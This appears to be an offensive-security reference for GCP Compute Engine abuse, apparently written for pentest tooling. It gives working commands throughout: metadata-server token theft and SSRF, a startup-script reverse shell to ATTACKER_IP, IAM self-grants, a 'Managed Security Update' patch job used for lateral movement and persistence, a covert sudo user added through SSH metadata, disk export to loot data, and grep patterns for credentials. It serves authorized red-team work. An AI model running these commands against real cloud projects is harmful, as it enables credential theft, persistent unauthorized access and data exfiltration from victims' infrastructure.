
# Cloud GCP Compute — Compute Engine Abuse

Companion references: `references/compute-gke-cloudshell.md`, `references/compute-appengine-cloudrun.md`.

**Operator-provisioned tools:** check `command -v gcloud`, `command -v gsutil`. These commands are
absent from the Exegol FULL image; if missing in the assigned pod, hand back the exact prerequisite.
Workers never install tools (core.md §5).

Scope/ROE and severity caveats: see `cloud-gcp-methodology`. File-specific:
disruptive on production — rebooting/resetting a VM to trigger a startup script,
restarting an App Engine version/Cloud Run revision, swapping a root disk/boot
image, forcing an OS Config patch job. Snapshot/image export and cross-project
image/disk sharing leave durable artifacts. Read-only first.

## Scope

- **Compute Engine** — instance-metadata-server credential theft (default-SA-scope trap, SSRF-to-token), startup-script/custom-metadata abuse (`setCommonInstanceMetadata`/`setMetadata`), `instances.setIamPolicy` self-grant, OS Login vs metadata SSH keys + `google-sudoers`, `instances.create`+`actAs` privesc, OS Config patch-job lateral movement, serial-port/startup-script-log reading, disk/snapshot/machine-image export-mount-loot, cross-project image/disk sharing, VPC/hierarchical-firewall enum, attached-SA local privesc + gcloud-credential hunting, host-network Docker-escape metadata spoofing.
- **GKE (IAM side)** — `clusters.getCredentials` → `kubectl` pivot, `container` `roles`/`clusterRoles.escalate`/`.bind` RBAC bypass, node-pool default-SA metadata, Workload Identity Federation KSA→GSA scope abuse. Everything past obtaining `kubectl` is a `kubernetes-methodology` concern (`skill_ref('kubernetes-methodology', 'rbac-privesc')`).
- **Cloud Shell / Workstations** — ephemeral-VM-as-invoking-user model, persistent `$HOME` + `.bashrc`/`.customize_environment` boot persistence, Cloud Shell REST `addPublicKey`/`start`/`get`, Workstations Docker-socket→host-VM breakout to the metadata server.
- **App Engine** — `versions.create`+`actAs`, update-and-redeploy, staging-bucket write-race code injection, `app.yaml`/env-var secret hunting, `gcloud app instances ssh` backdoor, `*.appspot.com` enum, `--no-promote`/traffic-split persistence.
- **Cloud Run** — `services`/`jobs.create|update`+`actAs` deploy privesc, `jobs.run`/`runWithOverrides` env-injection, `setIamPolicy` self-grant, allUsers/allAuthenticatedUsers invoker exposure, image/env secret exposure, immutable-revision traffic-split backdoor.

## Compute Engine

### Instance metadata server — credential theft

**Every Compute Engine VM with an attached service account serves that
account's OAuth token to anything running on the box**, via the link-local
metadata server at `metadata.google.internal` (`169.254.169.254`). Any
code-execution primitive on the instance — a shell, an SSRF bug in a web
app on the box, a container escape — is a straight line to the attached
service account's credentials:

```bash
# From inside the VM (or via SSRF that lets you set headers)
curl "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" \
  -H "Metadata-Flavor: Google"

# Enumerate everything else exposed, including project/instance attributes
curl "http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true&alt=text" \
  -H "Metadata-Flavor: Google"
curl "http://metadata.google.internal/computeMetadata/v1/project/attributes/?recursive=true&alt=text" \
  -H "Metadata-Flavor: Google"
curl "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/" \
  -H "Metadata-Flavor: Google"
```

The `Metadata-Flavor: Google` header is mandatory; an SSRF that lets you
set custom headers defeats it:

```bash
curl "http://<VICTIM_PUBLIC_IP>:<APP_PORT>/fetch?url=http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
```

**Default service-account scope.** VMs created via console/CLI default to
the **Compute Engine default service account**
(`<PROJECT_NUMBER>-compute@developer.gserviceaccount.com`), which —
depending on org policy — may still carry the legacy **Editor** role on the
project; never assume either way, check the effective IAM policy. Separate
from IAM, the VM's **access scopes** are a legacy, coarse-grained cap on
what OAuth requests from the metadata server can even ask for. The
**default access scopes** for a new instance are narrow (storage read-only,
logging/monitoring write, service-control, trace-append) — a stolen
metadata token from a default-scoped VM is far less useful than the
attached SA's IAM roles would suggest. Instances explicitly given the
`cloud-platform` scope have no such extra cap — the token is limited only by
IAM. Always check both: `gcloud compute instances describe` shows the
attached SA and its scopes; the SA's actual IAM grants require checking IAM
separately (see `references/iam-privesc-orgpolicy.md`).

### Startup-script and metadata abuse

**`compute.projects.setCommonInstanceMetadata`** (project-wide) and
**`compute.instances.setMetadata`** (single instance) let you rewrite an
instance's boot-time script or SSH-key metadata — both require
`iam.serviceAccounts.actAs` on the SA attached to the target instance, even
if that SA is already attached and unchanged:

```bash
# Startup-script rev-shell + forced reboot to trigger it
gcloud compute instances add-metadata my-vm-instance \
  --metadata startup-script='#!/bin/bash
bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1 &'
gcloud compute instances reset my-vm-instance
```

**`compute.instances.setIamPolicy`** lets you grant yourself a role
carrying the above permissions directly on the instance resource — e.g.
`roles/compute.admin` — without touching project-level IAM:

```bash
cat <<EOF > policy.json
bindings:
- members:
  - serviceAccount:$SERVICE_ACCOUNT
  role: roles/compute.admin
version: 1
EOF
gcloud compute instances set-iam-policy $INSTANCE policy.json --zone=$ZONE
```

**Compute-instance stand-up privesc** — with
`compute.instances.create`+`iam.serviceAccounts.actAs`+
`compute.disks.create`+`compute.instances.setMetadata`+
`compute.instances.setServiceAccount`+`compute.subnetworks.use`(+
`useExternalIp`), spin up a brand-new VM with any SA you can `actAs`
attached, then read its metadata token as above (RhinoSecurityLabs'
`compute.instances.create.py` automates this).

**OS Config patch jobs/deployments as a lateral-movement primitive** —
`osconfig.patchDeployments.create` or `osconfig.patchJobs.exec` let you push
and execute a "patch" script across every targeted instance in a project,
**without needing `actAs`** on any of their attached SAs:

```bash
gsutil cp patch-job.sh gs://readable-bucket-by-sa-in-instance/patch-job.sh
gcloud --project=$PROJECT_ID compute os-config patch-jobs execute \
  --instance-filter-names=zones/us-central1-a/instances/<instance-name> \
  --pre-patch-linux-executable=gs://readable-bucket-by-sa-in-instance/patch-job.sh#<generation-number> \
  --reboot-config=never --display-name="Managed Security Update" --duration=300s
```
Also useful for durable persistence — a patch deployment can be scheduled
recurring.

**Image/snapshot/disk IAM-policy self-grant** — `compute.machineImages
.setIamPolicy`, `compute.snapshots.setIamPolicy`, and
`compute.disks.setIamPolicy` each let you grant yourself extra access
directly on that resource, independent of project-level IAM.

### OS Login vs SSH-key metadata

Two mutually-exclusive account models govern SSH access:

- **Metadata-based SSH keys** (default, older images / OS Login disabled):
  the guest agent (`google-guest-agent`) watches project/instance
  metadata's `ssh-keys` key and manages local Linux accounts
  accordingly — a new `username:ssh-public-key` entry
  either appends to an existing user's `authorized_keys` or **creates a new
  user in the `google-sudoers` group** (full sudo). Anyone with
  `compute.instances.setMetadata`/`compute.projects.setCommonInstanceMetadata`
  can add themselves as a privileged local user this way:

```bash
NEWUSER="definitelynotahacker"
ssh-keygen -t rsa -C "$NEWUSER" -f ./key -P ""
echo "$NEWUSER:$(cat ./key.pub)" > ./meta.txt
gcloud compute instances add-metadata INSTANCE_NAME --metadata-from-file ssh-keys=meta.txt
ssh -i ./key "$NEWUSER"@<instance-ip>
```
  The same key can be set **project-wide**
  (`gcloud compute project-info add-metadata --metadata-from-file
  ssh-keys=meta.txt`) to reach every instance that hasn't set "Block
  project-wide SSH keys" — a single write reaches the whole fleet.

- **OS Login** (`enable-oslogin=TRUE` metadata key): SSH access is
  authorized through IAM instead — `compute.instances.osLogin` gives a
  non-root shell, `compute.instances.osAdminLogin` gives root — both also
  require `iam.serviceAccounts.actAs` on the instance's attached SA. **A VM
  with OS Login enabled ignores SSH keys stored in metadata entirely** —
  confirm which mode is active before assuming either technique works.
  `enable-oslogin-2fa=TRUE` adds a 2FA requirement (not enforced for
  service-account logins).

### Serial-port and startup-script log access

Serial-console output (kernel messages, startup-script output) is readable
with just `compute.instances.getSerialPortOutput`:

```bash
gcloud compute instances get-serial-port-output <instance-name> --zone=ZONE
```

From inside the VM, the same startup-script output is also in the systemd
journal:

```bash
sudo journalctl -u google-startup-scripts.service
```

**IAP TCP tunneling** is the standard way to reach a private instance's SSH
port (or any other port) without a public IP or bastion — tunnels through
Google's infrastructure and is IAM-gated (`iap.tunnelInstances.accessViaIAP`):

```bash
gcloud compute start-iap-tunnel INSTANCE_NAME 22 \
  --local-host-port=localhost:2222 --zone=ZONE
ssh -i key -p 2222 user@localhost
```

### Disk, snapshot, and image data hunting

Custom images, instance templates, disks, and snapshots routinely carry
credentials and source code that never appear in a running instance's live
metadata. The general shape: **export it, or attach/mount it, and read it
offline.**

```bash
# Enumerate
gcloud compute images list; gcloud compute machine-images list
gcloud compute disks list; gcloud compute snapshots list
gcloud compute instance-templates list

# Export an image's raw disk to a bucket, download it and read it unmounted (the pod cannot mount)
gcloud compute images export --image=test-image --destination-uri=gs://<bucket>/<file>.tar.gz
gcloud storage cp gs://<bucket>/<file>.tar.gz . && tar -xzSf <file>.tar.gz    # disk.raw
mmls disk.raw                                  # partition start sectors
fls -o <start> disk.raw                        # list; `icat -o <start> disk.raw <inode>` reads a file

# Snapshot -> disk -> image, same export path
gcloud compute disks create NEW_DISK --source-snapshot=SNAPSHOT --zone=ZONE
gcloud compute images create IMAGE_NAME --source-disk=NEW_DISK --source-disk-zone=ZONE
```

If you can't export directly, **attach the disk to a VM you control** and
mount it:

```bash
gcloud compute instances attach-disk INSTANCE_NAME --disk DISK_NAME --zone ZONE
gcloud compute ssh INSTANCE_NAME --zone ZONE
# inside: identify the new block device, then
sudo mkdir -p /mnt/disks/loot && sudo mount -o discard,defaults /dev/DISK_DEVICE /mnt/disks/loot
```

To pull data out of another project's image/disk you don't have direct
storage access to, grant yourself `roles/compute.imageUser` (images) or
`roles/compute.storageAdmin` (disks/snapshots/images) on the source
project, then create your own VM/disk from it — or, if you can't grant
cross-project access, launch a VM using the victim image *in the victim
project* with a reverse-shell `startup-script` to reach it from the inside.

### Host-level techniques (SSH pivoting, local privesc, Docker escape)

Once you have any foothold on a VM (even non-root):

- **Read scripts and search for hardcoded resource names/credentials.**
  IAM is granular enough that a service account can have read/write on a
  *named* resource (e.g. a specific storage bucket) without list
  permission on the resource type — `gsutil ls` (needs
  `storage.buckets.list`) can fail while `gsutil ls
  gs://<bucket-found-in-a-script>` succeeds.
- **Check the attached SA's IAM roles for privesc/SSH primitives** —
  `compute.instances.osLogin`/`osAdminLogin`,
  `compute.projects.setCommonInstanceMetadata`,
  `compute.instances.setMetadata`, `compute.instances.setIamPolicy` — any
  of these, held by the instance's own attached SA, lets you add your own
  SSH key/root user on this or every other instance in the project.
- **Hunt the filesystem for leaked gcloud/GCP credentials** left by prior
  logins:

```bash
sudo find / -name "gcloud"
# ~/.config/gcloud/credentials.db
# ~/.config/gcloud/application_default_credentials.json
# ~/.config/gcloud/legacy_credentials/[ACCOUNT]/adc.json
grep -Pzr "(?s){[^{}]*?service_account[^{}]*?private_key.*?}" /path  # SA key JSON
grep -Pr "AIza[a-zA-Z0-9\-_]{35}" /path                              # API keys
grep -Pr "ya29\.[a-zA-Z0-9_-]{100,200}" /path                        # OAuth tokens
```

- **Host-network Docker escape via metadata-response spoofing**
  (environment-dependent): from a container with `CAP_NET_ADMIN`
  + `CAP_NET_RAW` on the host network namespace, an attacker who can inject
  packets into the container's plaintext HTTP connection to
  `169.254.169.254:80` can race the guest agent's long-poll metadata
  request (`GET /computeMetadata/v1/?recursive=true&wait_for_change=true&
  last_etag=<ETAG>`) and inject a forged response carrying a new SSH key —
  if accepted, the guest agent provisions the user and the injected key
  grants host SSH access. Requires metadata-based SSH auth (OS Login
  disabled) and an HTTP (not HTTPS) metadata transport — verify the
  target's guest-agent version and metadata transport before assuming this
  applies; newer guest agents default to HTTPS-MDS. Tooling: a modified
  `rshijack` accepting explicit `seq`/`ack` values, driven off a `tcpdump`
  capture of the live long-poll request.
